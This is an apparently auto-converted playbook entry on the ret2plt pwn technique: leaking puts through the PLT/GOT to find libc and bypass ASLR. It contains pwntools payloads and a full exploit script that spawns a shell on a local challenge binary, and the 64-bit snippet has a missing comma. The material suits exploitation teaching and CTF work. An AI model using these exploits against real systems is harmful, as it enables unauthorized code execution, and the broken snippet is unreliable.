---
id: challenge-ret2plt-aa774a
name: Ret2plt
description: The goal of this technique would be to leak an address from a function from the PLT to be able to bypass ASLR. This is because if, for example, you leak the address of the function puts from the libc, you can then calculate where is the base of libc and calculate offsets to access other functions such as system. This can be done with a pwntools payload such as (from here): Note how puts (using the address from the PLT) is called with the address of puts located in the GOT (Global Offset Table). This is because by the time puts prints the GOT entry of puts, this entry will contain the exact add
category: pwn
triggers: [ret2plt, buffer_overflow, unknown]
tools: [python, pwntools]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-31a6a21e25b6
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2plt

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-31a6a21e25b6.json` (`TECH-36B36C8698F4A91D`)
**Source validation:** `imported`

## When to use

- Ret2plt
- buffer_overflow
- Unknown

## Steps

### 1. Basic Information

The goal of this technique would be to leak an address from a function from the PLT to be able to bypass ASLR. This is because if, for example, you leak the address of the function puts from the libc, you can then calculate where is the base of libc and calculate offsets to access other functions such as system. This can be done with a pwntools payload such as (from here): Note how puts (using the address from the PLT) is called with the address of puts located in the GOT (Global Offset Table).

```python
# 32-bit ret2plt
payload = flat(
    b'A' * padding,
    elf.plt['puts'],
    elf.symbols['main'],
    elf.got['puts']
)

# 64-bit
payload = flat(
    b'A' * padding,
    POP_RDI,
    elf.got['puts']
    elf.plt['puts'],
    elf.symbols['main']
)
```

### 2. Basic Information (command 2)

The goal of this technique would be to leak an address from a function from the PLT to be able to bypass ASLR. This is because if, for example, you leak the address of the function puts from the libc, you can then calculate where is the base of libc and calculate offsets to access other functions such as system. This can be done with a pwntools payload such as (from here): Note how puts (using the address from the PLT) is called with the address of puts located in the GOT (Global Offset Table).

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
libc = elf.libc
p = process()

p.recvline()

payload = flat(
    'A' * 32,
    elf.plt['puts'],
    elf.sym['main'],
    elf.got['puts']
)

p.sendline(payload)

puts_leak = u32(p.recv(4))
p.recvlines(2)

libc.address = puts_leak - libc.sym['puts']
log.success(f'LIBC base: {hex(libc.address)}')

payload = flat(
    'A' * 32,
    libc.sym['system'],
    libc.sym['exit'],
    next(libc.search(b'/bin/sh\x00'))
)

p.sendline(payload)

p.interactive()
```

## Placeholders to review

`POP_RDI`, `LIBC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
